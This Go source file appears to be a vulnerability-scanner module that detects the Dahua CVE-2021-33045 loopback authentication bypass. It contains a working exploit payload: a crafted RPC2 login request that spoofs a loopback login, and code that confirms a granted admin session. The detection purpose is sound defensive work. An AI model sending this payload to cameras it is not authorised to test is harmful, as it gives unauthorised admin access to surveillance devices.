package modules

import "encoding/json"

const cve202133045ID = "CVE-2021-33045"

type cve202133045 struct{}

func init() { Register(&cve202133045{}) }

func (m *cve202133045) ID() string       { return cve202133045ID }
func (m *cve202133045) Vendor() string   { return "dahua" }
func (m *cve202133045) Severity() string { return "critical" }
func (m *cve202133045) Description() string {
	return "Dahua loopback authentication bypass - crafted login packet spoofing a loopback source address grants an admin session without credentials"
}

func (m *cve202133045) Detect(ctx *ScanContext) *Match {
	if !ctx.HasBrand("dahua") {
		return nil
	}
	if ev := m.probeLoopbackLogin(ctx); ev != "" {
		return &Match{CVE: m.ID(), Severity: m.Severity(), Confidence: "high", Evidence: ev}
	}
	return nil
}

type rpc2LoopbackPayload struct {
	Method  string                 `json:"method"`
	Params  map[string]interface{} `json:"params"`
	ID      int                    `json:"id"`
	Session int                    `json:"session"`
}

func (m *cve202133045) probeLoopbackLogin(ctx *ScanContext) string {
	payload, err := json.Marshal(rpc2LoopbackPayload{
		Method: "global.login",
		Params: map[string]interface{}{
			"userName":      "admin",
			"ipAddr":        "127.0.0.1",
			"loginType":     "Loopback",
			"clientType":    "Local",
			"authorityType": "Default",
			"passwordType":  "Plain",
			"password":      "admin",
		},
		ID:      1,
		Session: 0,
	})
	if err != nil {
		return ""
	}
	resp, body, err := ctx.Post("/RPC2_Login", payload, "application/json", nil)
	if err != nil || resp.StatusCode != 200 {
		return ""
	}
	if !looksLikeDahuaLoopbackSuccess(body) {
		return ""
	}
	return "/RPC2_Login accepted a crafted loopback login without credentials"
}

func looksLikeDahuaLoopbackSuccess(body []byte) bool {
	var env struct {
		Result            bool            `json:"result"`
		Session           json.RawMessage `json:"session"`
		KeepAliveInterval json.RawMessage `json:"keepAliveInterval"`
	}
	if err := json.Unmarshal(body, &env); err != nil {
		return false
	}
	if !env.Result {
		return false
	}
	if len(env.Session) == 0 || string(env.Session) == "null" {
		return false
	}
	if len(env.KeepAliveInterval) == 0 || string(env.KeepAliveInterval) == "null" {
		return false
	}
	return true
}
